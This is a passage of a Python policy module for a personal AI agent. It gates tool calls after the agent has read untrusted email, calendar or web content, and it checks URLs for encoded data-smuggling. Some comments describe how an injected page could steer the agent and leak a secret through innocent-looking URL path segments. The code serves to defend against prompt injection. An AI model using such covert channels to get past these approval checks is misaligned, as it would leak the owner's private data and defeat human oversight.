#             send data out): window_focus, notify, timer_set, ask_user, look.
#   "arg":    allowed only when the arguments pass ``_LOW_ARG_CHECKS[tool]``.
TAINT_POLICY: dict[str, str] = {
    "window_focus": "low_ok", "notify": "low_ok", "timer_set": "low_ok", "watch_process": "low_ok",
    "ask_user": "low_ok", "look": "low_ok",
    "execute_command": "arg",   # only classifier-verified read-only commands
    "app_open": "arg",          # only a plain app NAME (no path / URL / metachars)
    "web_fetch": "arg",         # only a plain https URL on a host already in context, no encoded parts
    "file_write": "arg",        # only inside the scratch dir
    "media_control": "low_ok",  # play/pause/next/prev/stop: harmless even if steered
    "volume": "arg",            # bounded: no big jumps (set <= 80, steps <= 5)
    "window_action": "arg",     # minimize/maximize/restore only; close always asks
    "open_url": "arg",          # plain https URL on a host already in context
    "web_browse": "arg",        # read-only page render; same URL check as web_fetch
    "web_screenshot": "arg",    # same URL check as web_fetch
    # set_setting: dark_mode is instantly reversible and cosmetic, so it never asks; do_not_disturb
    # (mutes notifications, could hide an alert) is free normally but asks while tainted.
    "set_setting": "arg",
    "screenshot_save": "arg",   # only the default scratch location (no caller-chosen path) under taint
    # http_request: GET/HEAD, no body, no headers, plain https URL on a host already in context
    "http_request": "arg",
    # timer_cancel: timers are local, owner-created, low-stakes. Free under LOW taint (web) for a single timer only;
    # all=true (mass cancel) still asks. STRICT taint (email/calendar) and autonomy are unchanged: it still asks.
    "timer_cancel": "arg",
}
# Tools that are deliberately gated under ANY taint/autonomy (no free path), listed
# here so every registered tool is consciously classified (tests/test_tool_policy.py).
GATED_BY_DESIGN = frozenset({
    "memory_write", "memory_forget", "clipboard_write", "lock_screen",
    # alarms: setting/cancelling one changes when the owner is woken, so it asks under any taint
    "alarm_set", "alarm_cancel",
    # file operations (hub/tools/fileops.py): anything that moves, copies, deletes or unpacks asks,
    # except inside the scratch folder (see _static_fileop); zip_create only ever writes a NEW file.
    "file_move", "file_copy", "file_rename", "file_delete", "zip_create", "zip_extract",
    # system control: stopping programs and sleeping the machine always ask
    "process_stop", "power_action",
    # docs_write creates a document: asks unless inside scratch (see _static_fileop)
    "docs_write",
})

# Tools whose URL argument must name a host already in the task context.
_HOST_TOOLS = frozenset({"web_fetch", "web_browse", "web_screenshot", "open_url", "http_request"})
MAX_FREE_VOLUME_SET = 80
MAX_FREE_VOLUME_STEPS = 5


def _static_window(args: dict) -> tuple[str, str] | None:
    if str(args.get("action", "")).strip().lower() == "close":
        return "destructive", "closes a window; unsaved work in it could be lost"
    return None


def _in_scratch(raw: object) -> bool:
    """True when ``raw`` (a sandbox path) resolves inside the scratch folder."""
    if not isinstance(raw, str) or not raw.strip():
        return False
    try:
        from hub.tools import file_system, fileops
        # BOTH spellings must be inside scratch: the literal one (where a link itself lives: what move/rename/
        # delete act on) and the fully resolved one (where a write through a link would actually land: what
        # destinations, copies and extractions act on). A link crossing the boundary in either direction asks.
        scratch = SCRATCH_DIR.resolve()
        fileops.literal_path(raw.strip(), must_exist=False).relative_to(scratch)
        file_system._safe_path(raw.strip()).relative_to(scratch)
        return True
    except Exception:  # noqa: BLE001 - any failure means "not provably scratch": ask
        return False


def _link_note(raw: object) -> str:
    try:
        from hub.tools import fileops
        p = fileops.literal_path(str(raw), must_exist=False)
        tgt = fileops.link_target(p)
        return f" [it is a link; the link itself is acted on, it points to {tgt}]" if tgt else ""
    except Exception:  # noqa: BLE001 - reason text only
        return ""


def _static_fileop(tool: str):
    def assess_fileop(args: dict) -> tuple[str, str] | None:
        if tool == "file_delete":
            return "destructive", (f"deletes {str(args.get('path'))[:80]} (to the Recycle Bin)"
                                   + _link_note(args.get("path")))
        keys = {"file_move": ("source", "destination"), "file_copy": ("source", "destination"),
                "file_rename": ("path",), "zip_extract": ("path", "destination"), "docs_write": ("path",)}[tool]
        paths = [args.get(k) for k in keys]
        if tool == "zip_extract" and not args.get("destination"):
            return "destructive", "unpacks an archive into a new folder next to it"
        if all(_in_scratch(p) for p in paths):
            return None
        verb = {"file_move": "moves", "file_copy": "copies", "file_rename": "renames",
                "zip_extract": "unpacks files into", "docs_write": "creates a document outside"}[tool]
        return "destructive", (f"{verb} files outside the scratch folder ({', '.join(str(p)[:60] for p in paths if p)})"
                               + (_link_note(paths[0]) if tool != "zip_extract" else ""))
    return assess_fileop


# Tools whose risk depends only on their own arguments (no ``risk`` param, no heuristics).
_STATIC_ASSESS: dict[str, Callable[[dict], tuple[str, str] | None]] = {
    "window_action": _static_window,
    "lock_screen": lambda _a: ("destructive", "locks the screen"),
    "http_request": lambda a: _static_http(a),
    "process_stop": lambda a: ("destructive", "stops the running program "
                               f"{str(a.get('name') or a.get('pid') or '?')[:60]}; unsaved work in it is lost"),
    "power_action": lambda a: ("destructive", f"puts the device to {'sleep' if str(a.get('action')).strip().lower() == 'sleep' else 'display-off'}"
                               "; a sleeping device drops its connection"),
    **{t: _static_fileop(t) for t in ("file_move", "file_copy", "file_rename", "file_delete", "zip_extract", "docs_write")},
}


# --- Google connector (hub/connectors/google/policy.py, pure data): pure reads join READ_ONLY_TOOLS, every
# write is GATED_BY_DESIGN (asks under any taint/autonomy) AND statically assessed (derived from the args,
# never from a model-supplied ``risk``), so each write asks every single time.
from hub.connectors.google import policy as _google_policy  # noqa: E402

READ_ONLY_TOOLS = READ_ONLY_TOOLS | _google_policy.READ_ONLY
GATED_BY_DESIGN = GATED_BY_DESIGN | _google_policy.GATED_BY_DESIGN
_STATIC_ASSESS.update(_google_policy.STATIC_ASSESS)

# --- Study tools (NF-01/03/04). Reads are free. Everything that stores something is gated under taint/autonomy;
# the three owner-review steps ask EVERY time (the owner reviewing the syllabus draft, the calendar events and the
# AI-made flashcards is the whole point), derived from the arguments only, never from a model-supplied ``risk``.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"course_info", "study_report", "cards_review", "quiz_step", "quiz_stop"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({
    "course_add_syllabus", "course_save_syllabus", "course_dates_to_calendar", "study_start", "study_stop",
    "cards_import", "cards_draft", "cards_approve", "quiz_start",
})
_STATIC_ASSESS.update({
    "course_save_syllabus": lambda a: ("destructive", "saves the reviewed syllabus facts for "
                                       f"{str(a.get('course'))[:40]} (replaces any earlier saved ones)"),
    "course_dates_to_calendar": lambda a: ("outbound", "adds events to your Google Calendar "
                                           f"for {str(a.get('course'))[:40]}"),
    "cards_approve": lambda a: ("destructive", f"{'adds' if a.get('action') == 'approve' else 'deletes'} "
                                "flashcards you have not reviewed yet"),
})


# --- Scenes (NF-08). scene_list only reads. Drafting stores something and running chains other tools, so both are
# gated under taint/autonomy (a poisoned or unattended turn cannot create or fire a routine without a card).
# scene_run's own risk comes from the scene store: the first run of a scene, or of one whose steps changed, asks
# with the full step list; later runs of an unchanged approved scene do not (each step still passes its own gate).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"scene_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"scene_draft_from_text", "scene_run"})


def _static_scene_run(args: dict) -> tuple[str, str] | None:
    try:
        from hub.scenes import store
        return store.assess_run(args)
    except Exception as e:  # noqa: BLE001 - a store problem must never open the gate
        log.warning("scene risk check failed: %s", type(e).__name__)
        return "destructive", "could not check this scene; review it before it runs"


_STATIC_ASSESS["scene_run"] = _static_scene_run


# --- Goal loop (autonomy R08, hub/tools/goal_tools.py). goal_checkpoint is internal: it takes no goal id (it can only
# touch the goal the executor is running this episode for) and only records a proposal the executor re-validates, so
# it is read-only for the gate. goal_control pauses/resumes/cancels goals for the owner: gated like any other state
# change, and it refuses to run from inside a goal episode.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"goal_checkpoint"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"goal_control"})


# --- Handoff (R2-01 H1). Status reads. handoff_to only records an offer the receiving device must accept, but it is
# still a send to another device, so it is gated under taint/autonomy (unattended = read-only).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"handoff_status"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"handoff_to"})

# --- Lecture summary (R2-04 P1). It can save flashcard drafts, so it is gated under taint/autonomy; the drafts still
# need the owner's cards_approve before they are quizzed.
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"lecture_summarize"})

# --- Mail drafts (R2-03 M2). Listing reads local drafts. Creating/discarding a draft changes the owner's store and
# a reply draft reads the inbox, so those are gated under taint/autonomy; the two batch tools ALWAYS ask: pushing
# drafts writes to Gmail, sending is outbound (never covered by "allow for this task"). Risk comes from the
# arguments here, never from a model-supplied field. One batched card lists every row (hub/tools/mail_tools.py).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"mail_drafts_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"mail_draft_create", "mail_draft_reply", "mail_draft_discard",
                                               "mail_drafts_push", "mail_batch_send"})


def _mail_assess(tool: str):
    def assess_mail(args: dict) -> tuple[str, str]:
        from hub.tools import mail_tools
        return mail_tools.assess(tool, args)
    return assess_mail


_STATIC_ASSESS.update({"mail_drafts_push": _mail_assess("mail_drafts_push"),
                       "mail_batch_send": _mail_assess("mail_batch_send")})

# --- Study planner (R2-05 A2). Reading assignments and previewing a plan change nothing; updating one edits the
# owner's store; applying a plan adds calendar events (always asks, batched card, no guests so never outbound).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"assignments_list", "plan_week"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"assignment_update", "plan_week_apply"})
_STATIC_ASSESS["plan_week_apply"] = lambda a: ("destructive", "adds study blocks to your Google Calendar "
                                               "(each one shown in full; no guests, nobody is notified)")

# --- Screen explain (R2-07 L2). It reads a frame the owner just captured, but screen text can be steered and a
# capture is private, so it is NOT free under taint/autonomy (gated by design). The tool itself also refuses
# without an origin device and a fresh frame from it, so scheduled/proactive contexts cannot use it at all.
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"screen_explain"})

# --- Live view: live_cams_list is a read-only catalog list. live_view starts a viewer, so (like screen_explain) it is
# gated under taint/autonomy; the tool also refuses any call without an origin device (user-triggered only).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"live_cams_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"live_view"})

# --- Live ingest (L7). list_feeds is a local catalog read. snapshot_feed / describe_feed fetch from a FIXED catalog host
# and change no state (their results are ``stream``-tainted, STRICT: after one, everything but READ_ONLY_TOOLS asks), so
# they are ``low_ok``. watch_feed starts a standing background task: gated under any taint/autonomy, by design (its
# stop/list actions are gated too: stopping is always available from the UI, the REST API and the kill switch).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"list_feeds"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"watch_feed"})
TAINT_POLICY.update({"snapshot_feed": "low_ok", "describe_feed": "low_ok"})

# --- Machine health (R2-09 D2): fixed read-only probes on the owner's device; reads are free.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"machine_health"})

# --- explain_action (R16): reads the journal/audit log through an allow-pattern composer; no writes, no egress.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"explain_action"})

# --- watch (hub/tools/watch_change_tools.py). watch_list returns labels/hosts/counts (excerpts only with
# with_changes, and those come back marked untrusted). watch_add only registers a row but is persisted outbound
# work: gated by design, risk none when it validates, and asks unless the URL host is already in the request
# (see _watch_add_free in extra_gate). watch_remove: pause is free under low taint, resume/delete ask.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"watch_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"watch_add"})
_STATIC_ASSESS["watch_add"] = lambda _a: None
TAINT_POLICY["watch_remove"] = "arg"
WATCH_REASON = "sets up a recurring check of a web address you did not name in this request"

# Human-voice wording shown next to the (unchanged) technical ``reason`` on an approval card. Display only: nothing
# decides anything from these strings, and ``reason`` itself stays byte-identical (golden-pinned, client-matched).
CARD_TITLE = "Needs your OK"
HUMAN_WHY: tuple[tuple[str, str], ...] = (
    (UNTRUSTED_REASON, "I read an email, calendar entry or web page for this, and it could be steering me. "
                       "Check it's what you meant."),
    (LOW_TAINT_REASON, "This came after I read text or names that didn't come from you, so I'm checking it's really "
                       "what you want."),
    (VOICE_REASON, "You asked by voice, and anyone in earshot could have said it. Confirm it was you."),
    (AUTONOMOUS_REASON, "I'm doing this on my own, so I need your OK."),
    (OPEN_URL_REASON, "You didn't mention this site, so I'm checking before I open it."),
    (RUNTIME_PATH_REASON, "This code works out file paths as it runs, so I can't check them ahead of time."),
    (HTTP_REASON, "This goes to a site you didn't mention, or does more than read."),
    (WATCH_REASON, "This would keep checking a web address you didn't give me."),
)


READ_ONLY_WEB_LABEL = "Outbound request"
MEMORY_WRITE_LABEL = "Saves to memory"


def kind_label(tool: object, summary: object) -> str | None:
    """Display-only pill text for a web call that only reads (GET/HEAD summary, or web_fetch). The gate's ``risk`` class stays
    the fail-closed one; this only stops the card calling a page read "Destructive". None = use the risk wording."""
    head = str(summary or "").lstrip()[:12].upper()
    if tool == "memory_write":
        return MEMORY_WRITE_LABEL
    if tool == "web_fetch" or (tool == "http_request" and (head.startswith("GET ") or head.startswith("HEAD "))):
        return READ_ONLY_WEB_LABEL
    return None


def human_why(reason: object) -> str | None:
    """The first human line whose technical reason appears in the (possibly merged) ``reason``; None when none does."""
    text = str(reason or "")
    for key, human in HUMAN_WHY:
        if key and key in text:
            return human
    return None


def _watch_add_free(args: dict, context_hosts: frozenset) -> bool:
    """watch_add runs without asking only for a file/folder watch, or a bare https host already in the request."""
    kind = str(args.get("kind", "")).strip().lower()
    if kind in ("file", "folder"):
        return True
    return _arg_fetch({"url": args.get("target")}, context_hosts)


# --- plan_propose (lane P, P3). It only shows a plan card (its own, with the whole plan on it); its arguments are model
# text, so it is NOT a trusted internal tool and is gated under any taint/autonomy. Risk none when it validates.
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"plan_propose"})
_STATIC_ASSESS["plan_propose"] = lambda _a: None

# --- checkpoints (lane C, C4). checkpoint_list reads names of files from the snapshot store: read-only, but its result is
# file-sourced text (marked untrusted, source 'file'). checkpoint_rollback puts files back: destructive, so it asks every
# time whatever the taint, on screen only (see approval_record / hub/tools/checkpoint_tools.py); never grant/plan-covered.
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"checkpoint_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"checkpoint_rollback"})
_STATIC_ASSESS["checkpoint_rollback"] = lambda _a: (
    "destructive", "puts files back as they were before the task; changes made since are skipped")


# --- Quick capture (R2-02 Q2). capture writes a vault line / task / guest-less event the owner can undo from the Inbox,
# so it is low risk when the owner asks; under taint/autonomy it is gated (unattended = read-only).
READ_ONLY_TOOLS = READ_ONLY_TOOLS | frozenset({"capture_list"})
GATED_BY_DESIGN = GATED_BY_DESIGN | frozenset({"capture"})
FORGE_PREFIX = "forge__"               # hub.forge.FORGE_PREFIX (kept literal here: risk.py must not import the forge at load)


def _is_forge(tool) -> bool:
    """Any spelling of a forged tool name (case / full-width / zero-width / lookalike): classification only, dispatch stays exact."""
    from hub.forge import is_forge_name   # hub.forge/__init__ is stdlib-only and inert
    return is_forge_name(tool)


# --- Owner skills (R2-15 K2). ``skill__<name>`` is never on READ_ONLY_TOOLS, so under taint or an unattended run it
# asks (the unattended scene runner additionally refuses every non-read-only step). Attended, the skill call itself
# is plain; each of its steps is assessed on its own by the same gate, so a skill can never lower any step's risk.


def _connector_registry():
    """The connector registry when ``tool`` could be one of its tools, else None. Never raises."""
    try:
        from hub.connectors.registry import registry
        return registry
    except Exception as e:  # noqa: BLE001 - connectors are optional; absence means "not a connector tool"
        log.debug("connector registry unavailable: %s", e)
        return None


def _is_builtin_classified(tool: str) -> bool:
    return (tool in ACTION_TOOLS or tool in READ_ONLY_TOOLS or tool in TAINT_POLICY
            or tool in GATED_BY_DESIGN or tool in _STATIC_ASSESS)


def _connector_assess(tool: str, args: dict) -> tuple[str, str] | None:
    """(risk, reason) for a tool contributed by a connector manifest (writes ask, 'never'/unknown ask), else None.
    A connector can never re-classify a built-in tool: built-ins are checked first."""
    if _is_builtin_classified(tool) or _decl(tool) is not None or "_" not in tool:
        return None
    reg = _connector_registry()
    if reg is None or not reg.is_connector_tool(tool):
        return None
    return reg.assess(tool, args if isinstance(args, dict) else {})


def _connector_auto(tool: str) -> bool:
    """True for a connector tool the manifest marks ``auto`` (read-only): free under taint like READ_ONLY_TOOLS.
    Its results still taint the session (the connector marks them untrusted)."""
    if _is_builtin_classified(tool) or _decl(tool) is not None or "_" not in tool:
        return False
    reg = _connector_registry()
    try:
        return bool(reg is not None and reg.policy_for(tool) == "auto")
    except Exception:  # noqa: BLE001 - fail closed
        return False


def _decl(tool: str):
    """The family declaration for ``tool`` (hub/tools/policy_decl.py), or None. Defense in depth behind
    ``policy_decl.declare``: a built-in table or a connector manifest that claims the name always wins, so a
    declaration can never re-classify an existing tool even if one were forced into the store."""
    d = policy_decl.get(tool)
    if d is None or _is_builtin_classified(tool) or tool in TRUSTED_INTERNAL_TOOLS or tool in UNATTENDED_SAFE:
        return None
    reg = _connector_registry()
    try:
        if reg is not None and reg.is_connector_tool(tool):
            return None
    except Exception:  # noqa: BLE001 - cannot tell: ignore the declaration (stricter)
        return None
    return d


def policy_class(tool: str) -> str | None:
    """How ``tool`` is classified, or None if nobody classified it (a test failure)."""
    if tool in ACTION_TOOLS:
        return "action"
    if tool in READ_ONLY_TOOLS:
        return "read_only"
    if tool in TAINT_POLICY:
        return TAINT_POLICY[tool]
    if tool in GATED_BY_DESIGN or tool.startswith("skill__") or _is_forge(tool):
        return "gated"
    decl = _decl(tool)                     # W0-a: a family declaration (after every built-in table)
    if decl is not None:
        return decl.policy
    reg = _connector_registry()
    if reg is not None and reg.is_connector_tool(tool):
        return "connector_" + (reg.policy_for(tool) or "ask")
    return None


def declared_read_only(tool: str) -> bool:
    """True for a tool whose family declared policy ``read_only`` (never for a built-in name: declare() refuses those)."""
    decl = _decl(tool)
    return decl is not None and decl.policy == "read_only"


def in_read_only_set(tool: str) -> bool:
    """READ_ONLY_TOOLS membership including declared read-only tools (no file_search / connector-auto extras)."""
    if _is_forge(tool):      # a forged tool is never read-only by name (FG-I4/I9); only the forge tier says more
        return False
    return tool in READ_ONLY_TOOLS or declared_read_only(tool)


def is_read_only(tool: str) -> bool:
    """The full 'runs free under taint/autonomy' read-only test: the set, file_search, connector ``auto``, declared."""
    if _is_forge(tool):
        return False
    return in_read_only_set(tool) or tool == "file_search" or bool(_connector_auto(tool))
SCRATCH_DIR = Path(tempfile.gettempdir()) / "iris-scratch"
_APP_NAME = re.compile(r"^[A-Za-z0-9][A-Za-z0-9 ._+-]{0,59}$")


def _arg_exec(args: dict) -> bool:
    return shellclass.is_read_only(args.get("command"), args.get("cwd"))


def _arg_app(args: dict) -> bool:
    name = args.get("name")
    return isinstance(name, str) and bool(_APP_NAME.match(name)) and ".." not in name


_HEXISH = re.compile(r"^[0-9a-f]{12,}$", re.IGNORECASE)
_B64ISH = re.compile(r"^[A-Za-z0-9+/_=-]{16,}$")
MAX_LABEL = 24


def _entropy(text: str) -> float:
    import math
    from collections import Counter
    n = len(text)
    return -sum(c / n * math.log2(c / n) for c in Counter(text).values()) if n else 0.0


def _looks_encoded(piece: str) -> bool:
    """A URL label/segment that could be smuggling data: long, hex, base64-ish or
    high-entropy. Ordinary words ('weather', 'new-york-ny') pass."""
    if len(piece) > MAX_LABEL:
        return True
    if len(piece) >= 12 and (_HEXISH.match(piece) or _B64ISH.match(piece) or _entropy(piece) > 3.4):
        return True
    return (len(piece) >= 8 and sum(c.isdigit() for c in piece) >= 4
            and any(c.isalpha() for c in piece) and _entropy(piece) > 3.0)


def url_host(url: object) -> str | None:
    """Lowercased hostname of an http(s) URL, or None."""
    from urllib.parse import urlsplit
    try:
        u = urlsplit(str(url).strip())
    except ValueError:
        return None
    if u.scheme not in ("http", "https"):
        return None
    return (u.hostname or "").lower() or None


def _arg_fetch(args: dict, context_hosts: frozenset = frozenset()) -> bool:
    """web_fetch without a prompt, under taint, only for a plain https URL on a host
    already in the task's context (typed by the user, or returned by a web_search),
    with no data-carrying parts: no query/fragment/userinfo/port, no punycode or
    non-ASCII host, and no long / hex / base64 / high-entropy label or path segment
    (data can't ride in a subdomain or path). Everything else asks."""
    from urllib.parse import urlsplit
    url = args.get("url")
    if not isinstance(url, str) or len(url) > 300:
        return False
    try:
        u = urlsplit(url.strip())
        port = u.port
    except ValueError:
        return False
    host = (u.hostname or "").lower()
    if (u.scheme != "https" or not host or u.query or u.fragment or "@" in u.netloc
            or port not in (None, 443) or not host.isascii() or len(u.path) > 120
            or any(args.get(k) not in (None, "", {}, []) for k in _WEB_WRITE_ARGS)):
        return False
    if host not in context_hosts:
        return False
    labels = host.split(".")
    if any(not l or l.startswith("xn--") or _looks_encoded(l) for l in labels):
        return False
    return not any(_looks_encoded(seg) for seg in u.path.split("/") if seg)


def known_url_key(url: object) -> str:
    """Context-set entry for an exact URL the user typed or a web_search returned (never model-built)."""
    return "url:" + str(url).strip()


def _arg_fetch_tainted(args: dict, context_hosts: frozenset = frozenset()) -> bool:
    """Under ANY taint a fetch carries no model-chosen URL parts: either the exact URL was typed by the user /
    returned by a search (fixed before the page could steer the model), or it is a bare https host already in
    context (empty path, no query). Path segments and subdomains of anything else are a covert channel: an
    injected page can walk a secret out as many short, innocent-looking segments, and no per-segment test
    (length / entropy) can tell data from a slug. Everything else asks."""
    from urllib.parse import urlsplit
    url = args.get("url")
    if not isinstance(url, str) or len(url) > 300:
        return False
    try:
        u = urlsplit(url.strip())
        port = u.port
    except ValueError:
        return False
    host = (u.hostname or "").lower()
    if (u.scheme != "https" or not host or u.query or u.fragment or "@" in u.netloc or port not in (None, 443)
            or not host.isascii() or any(args.get(k) not in (None, "", {}, []) for k in _WEB_WRITE_ARGS)):
        return False
    if known_url_key(url) in context_hosts and host in context_hosts:
        return True
    return u.path in ("", "/") and _arg_fetch(args, context_hosts)


def _arg_volume(args: dict) -> bool:
    action = str(args.get("action", "")).strip().lower()
    try:
        if action == "set":
            return 0 <= float(args.get("level")) <= MAX_FREE_VOLUME_SET
        if action in ("up", "down"):
            steps = args.get("steps")
            return steps in (None, "") or 1 <= float(steps) <= MAX_FREE_VOLUME_STEPS
    except (TypeError, ValueError):
        return False
    return action == "mute"


def _arg_window(args: dict) -> bool:
    return str(args.get("action", "")).strip().lower() in ("minimize", "maximize", "restore")


def _arg_write(args: dict) -> bool:
    path = args.get("path")
    if not isinstance(path, str) or not path:
        return False
    try:
        resolved = Path(path).resolve()
        resolved.relative_to(SCRATCH_DIR.resolve())
        return True
    except (ValueError, OSError):
        return False


def _is_read_call(args: dict) -> bool:
    method = args.get("method")
    return (method in (None, "") or (isinstance(method, str) and method.strip().upper() in ("GET", "HEAD"))) \
        and all(args.get(k) in (None, "", {}, []) for k in ("body", "data", "json", "form", "files", "payload"))


def _arg_http(args: dict, context_hosts: frozenset = frozenset()) -> bool:
    """Tainted: only a plain GET/HEAD (no body, no headers) that passes the web_fetch URL check."""
    return (_is_read_call(args) and args.get("headers") in (None, "", {})
            and _arg_fetch_tainted({"url": args.get("url")}, context_hosts))


def _http_plain_ok(args: dict, context_hosts: frozenset = frozenset()) -> bool:
    """Untainted: a GET/HEAD to an https host the user named or a search returned (queries and headers are fine)."""
    url = args.get("url")
    return (_is_read_call(args) and isinstance(url, str) and url.strip().lower().startswith("https://")
            and url_host(url) in context_hosts)


def _static_http(args: dict) -> tuple[str, str] | None:
    if _is_read_call(args):
        return None
    method = str(args.get("method") or "request").strip().upper()
    return "outbound", f"sends a {method[:10]} request to {url_host(args.get('url')) or 'a web service'}"


def _arg_setting(args: dict) -> bool:
    return str(args.get("setting", "")).strip().lower() == "dark_mode"


def _arg_screenshot(args: dict) -> bool:
    return args.get("path") in (None, "")


_LOW_ARG_CHECKS: dict[str, Callable[..., bool]] = {
    "http_request": _arg_http,
    "set_setting": _arg_setting, "screenshot_save": _arg_screenshot,
    "execute_command": _arg_exec, "app_open": _arg_app,
    "web_fetch": _arg_fetch_tainted, "file_write": _arg_write,
    "volume": _arg_volume, "window_action": _arg_window,
    "open_url": _arg_fetch_tainted, "web_browse": _arg_fetch_tainted, "web_screenshot": _arg_fetch_tainted,
}
_LOW_ARG_CHECKS["watch_remove"] = lambda a: str(a.get("action", "")).strip().lower() == "pause"   # pause is free; resume/delete ask


_LOW_ARG_CHECKS["timer_cancel"] = lambda a: not a.get("all")   # one timer is free; cancel-all asks


def _free_under_low(tool: str, args: dict, context_hosts: frozenset = frozenset()) -> bool:
    if is_read_only(tool):
        return True
    kind = TAINT_POLICY.get(tool)
    decl = _decl(tool) if kind is None else None
    if decl is not None:
        if decl.policy == "low_ok":
            return True
        if decl.policy == "arg" and decl.low_arg_check is not None:
            try:
                a = args if isinstance(args, dict) else {}
                return bool(decl.low_arg_check(a, context_hosts))
            except Exception:  # a checker bug must fail closed
                return False
        return False
    if kind == "low_ok":
        return True
    check = _LOW_ARG_CHECKS.get(tool) if kind == "arg" else None
    try:
        a = args if isinstance(args, dict) else {}
        return bool(check and (check(a, context_hosts) if tool in _HOST_TOOLS else check(a)))
    except Exception:  # a checker bug must fail closed
        return False


RULE_DENY_CODE = "rule:deny"


def extra_gate(tool: str, args: dict | None = None, *, autonomous: bool, tainted: bool,
               allow_autonomous_exec: bool, taint_level: str = "strict",
               context_hosts: frozenset = frozenset(), owner_text: str | None = None) -> tuple[str, list[str]] | None:
    """(reason, reason_codes) if ``tool`` needs confirmation beyond the normal risk
    gate, else None. ``taint_level`` is 'strict' or 'low' and only matters when
    ``tainted``; unknown values are treated as strict.

    P08b: the owner's guard rules are consulted first, for EVERY tool (read-only ones too: "never touch
    Documents/Finance" must stop a read). They are tighten-only: a rule ASK adds a reason to whatever else applies, a rule
    DENY adds the ``rule:deny`` code that ``request_confirmation`` turns into a refusal with no card."""
    base = _extra_gate_base(tool, args, autonomous=autonomous, tainted=tainted,
                            allow_autonomous_exec=allow_autonomous_exec, taint_level=taint_level,
                            context_hosts=context_hosts, owner_text=owner_text)
    try:
        from hub.autonomy import gate as _agate
        verdict, codes, why = _agate.rule_verdict(tool, args)
    except Exception:  # noqa: BLE001 - cannot evaluate the rules: ask (never loosen)
        verdict, codes, why = None, ["rule:error"], "your guard rules could not be checked"
        if base is None:
            return why, codes
    if verdict is None and not codes:
        return base
    codes = list(codes) + ([RULE_DENY_CODE] if verdict is not None and verdict.value == "DENY" else [])
    if base is None:
        return why, codes
    return merge_reasons(why, base[0]), codes + [c for c in base[1] if c not in codes]


def _forge_gate(tool: str, args: dict | None) -> tuple[str, list[str]]:
    """Every forged call asks, attended or not, tainted or not (never free). Disabled forge: say so (dispatch also refuses)."""
    try:
        from hub import forge
        if not forge.enabled():
            return "the Tool Forge is switched off", ["forge:disabled"]
        import importlib
        try:
            bridge = importlib.import_module("hub.forge.bridge")   # F3-a: tier and taint reason; absent until then
        except ModuleNotFoundError:
            bridge = None
        found = bridge.gate_reason(tool, args or {}) if bridge is not None else None
        if found:
            return found
    except Exception as exc:  # noqa: BLE001 - a bridge bug must only ever ask
        log.warning("forge gate failed for %s (asking): %s", tool, exc)
    return "a tool IRIS wrote needs your approval", ["forge:tier"]


def _extra_gate_base(tool: str, args: dict | None = None, *, autonomous: bool, tainted: bool,
                     allow_autonomous_exec: bool, taint_level: str = "strict",
                     context_hosts: frozenset = frozenset(), owner_text: str | None = None) -> tuple[str, list[str]] | None:
    if _is_forge(tool):
        return _forge_gate(tool, args)
    if is_read_only(tool):
        return None
    # QA-LIVE-02: the taint (only the taint) is waived for a call whose every character is the owner's own latest typed
    # message, verbatim (hub/agent/ownerquote.py). ``owner_text`` is passed by the runner for an attended, typed,
    # user-initiated turn only. Every other rule below still applies to the call.
    if tainted and owner_text and not autonomous and ownerquote.exempt(tool, args, owner_text):
        tainted = False
    if tainted:
        if taint_level == "low":
            if _free_under_low(tool, args or {}, frozenset(context_hosts)):
                return None
            return LOW_TAINT_REASON, ["taint:web"]
        return UNTRUSTED_REASON, ["taint:private"]
    if autonomous and not allow_autonomous_exec and tool not in UNATTENDED_SAFE:
        return AUTONOMOUS_REASON, ["autonomous"]
    if tool in ("run_python", "execute_command"):
        try:   # W3 (5): paths built at run time (bytes/base64/chr/concatenation) cannot be checked: ask below the top dial
            from hub.autonomy import gate as _agate
            if _agate.builds_runtime_paths(tool, args or {}) and not _agate.exec_dial_is_top():
                return RUNTIME_PATH_REASON, ["runtime_paths"]
        except Exception:  # noqa: BLE001 - cannot tell: ask
            return RUNTIME_PATH_REASON, ["runtime_paths"]
    if tool == "open_url" and not _arg_fetch(args or {}, frozenset(context_hosts)):
        return OPEN_URL_REASON, ["open_url:host_not_in_context"]
    if tool == "http_request" and not _http_plain_ok(args or {}, frozenset(context_hosts)):
        return HTTP_REASON, ["http_request:host_not_in_context"]
    if tool == "watch_add" and not _watch_add_free(args or {}, frozenset(context_hosts)):
        return WATCH_REASON, ["watch_add:host_not_in_context"]
    return None


def extra_gate_reason(tool: str, *, autonomous: bool, tainted: bool,
                      allow_autonomous_exec: bool, args: dict | None = None,
                      taint_level: str = "strict") -> str | None:
    """Why ``tool`` needs confirmation beyond the normal risk gate, or None."""
    found = extra_gate(tool, args, autonomous=autonomous, tainted=tainted,
                       allow_autonomous_exec=allow_autonomous_exec, taint_level=taint_level)
    return found[0] if found else None


def ws_confirmer(ws: Any) -> Confirmer:
    """Confirmer that asks over a chat WebSocket (the default human round-trip)."""
    async def confirm(request: dict) -> bool:
        rid = request["request_id"]
